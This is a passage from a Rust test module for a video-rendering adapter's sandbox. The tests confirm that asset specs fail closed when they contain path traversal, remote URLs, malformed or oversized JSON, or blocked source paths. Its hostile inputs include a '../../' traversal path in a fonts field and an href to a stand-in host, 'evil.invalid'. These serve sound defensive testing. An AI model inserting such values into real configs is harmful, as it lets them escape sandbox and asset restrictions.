            adapter.verify_target_assets(&proj, &proj, Some(Path::new("work/shot-dep/spec.json"))),
            Err(CodeFilmError::SandboxRejected(_))
        ));
        assert!(matches!(
            verify_workdir_clean(&proj, &proj, Some(Path::new("work/shot-dep/spec.json"))),
            Err(CodeFilmError::SandboxRejected(_))
        ));
        std::fs::remove_file(&hostile_js).expect("remove hostile js");

        // 4. Plural and HTML/CSS/href/url path-bearing keys must be inspected recursively.
        std::fs::create_dir_all(proj.join("fonts")).expect("fonts dir");
        std::fs::write(proj.join("fonts/CommercialSans.otf"), b"otf").expect("commercial font");
        let plural_shot = proj.join("work/shot-plural");
        std::fs::create_dir_all(&plural_shot).expect("plural shot dir");
        std::fs::write(
            plural_shot.join("spec.json"),
            r#"{"fonts":["../../fonts/CommercialSans.otf"]}"#,
        )
        .expect("write plural fonts spec");
        assert!(matches!(
            adapter.verify_target_assets(
                &proj,
                &proj,
                Some(Path::new("work/shot-plural/spec.json")),
            ),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        let url_shot = proj.join("work/shot-url");
        std::fs::create_dir_all(&url_shot).expect("url shot dir");
        std::fs::write(
            url_shot.join("spec.json"),
            r#"{"href":"https://evil.invalid/style.css"}"#,
        )
        .expect("write url spec");
        assert!(matches!(
            adapter.verify_target_assets(&proj, &proj, Some(Path::new("work/shot-url/spec.json"))),
            Err(CodeFilmError::UrlBlocked(_))
        ));

        // 5. Malformed JSON spec must fail closed instead of returning empty deps.
        let bad_json_shot = proj.join("work/shot-malformed");
        std::fs::create_dir_all(&bad_json_shot).expect("malformed shot dir");
        std::fs::write(bad_json_shot.join("spec.json"), "{not valid json")
            .expect("write malformed json");
        assert!(matches!(
            adapter.verify_target_assets(
                &proj,
                &proj,
                Some(Path::new("work/shot-malformed/spec.json")),
            ),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        // 6. Oversized (> 2 MiB) JSON spec and source files must fail closed.
        let big_shot = proj.join("work/shot-oversized");
        std::fs::create_dir_all(&big_shot).expect("big shot dir");
        let padding = "a".repeat(MAX_ASSET_CONTENT_SCAN_BYTES + 64);
        std::fs::write(
            big_shot.join("spec.json"),
            format!("{{\"note\":\"{padding}\"}}"),
        )
        .expect("write oversized spec");
        assert!(matches!(
            adapter.verify_target_assets(&proj, &proj, Some(Path::new("work/shot-oversized/spec.json"))),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        let big_src_dir = tmp.path().join("big-src");
        std::fs::create_dir_all(&big_src_dir).expect("big src dir");
        let mut big_js = " ".repeat(MAX_ASSET_CONTENT_SCAN_BYTES + 32);
        big_js.push_str("demos/_shared/hero");
        std::fs::write(big_src_dir.join("scene.js"), big_js).expect("write oversized js");
        assert!(matches!(
            adapter.verify_workdir_assets(&big_src_dir),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        // 7. Source content markers must block demos/_shared/hero and demos/long_scroll/frames.
        for (idx, marker) in ["demos/_shared/hero", "demos/long_scroll/frames"]
            .iter()
            .enumerate()
        {
            let marker_dir = tmp.path().join(format!("marker-{idx}"));
            std::fs::create_dir_all(&marker_dir).expect("marker dir");
            std::fs::write(
                marker_dir.join("scene.js"),
                format!("const img = '{marker}/frame01.png';"),
            )
            .expect("write marker js");
            assert!(
                matches!(
                    adapter.verify_workdir_assets(&marker_dir),
                    Err(CodeFilmError::SandboxRejected(_))
                ),
                "expected source content scan to block {marker}"
            );
        }

        // 8. opts.audio_rel must be validated by render_spec_with_options before spawning.
        let audio_shot = proj.join("work/shot-audio");
        std::fs::create_dir_all(&audio_shot).expect("audio shot dir");
        std::fs::write(audio_shot.join("spec.json"), "{}").expect("write clean spec");
        let err = adapter
            .render_spec_with_options(
                &proj,
                &audio_shot,
                Some(Path::new("work/shot-audio/spec.json")),
                Path::new("work/shot-audio/out.mp4"),
                &HuashuRenderSpecOptions {
                    audio_rel: Some(PathBuf::from("demos/_shared/hero/vo.wav")),
                    ..Default::default()
                },
            )
            .expect_err("disallowed audio_rel must fail before spawning");
        assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
    }
}
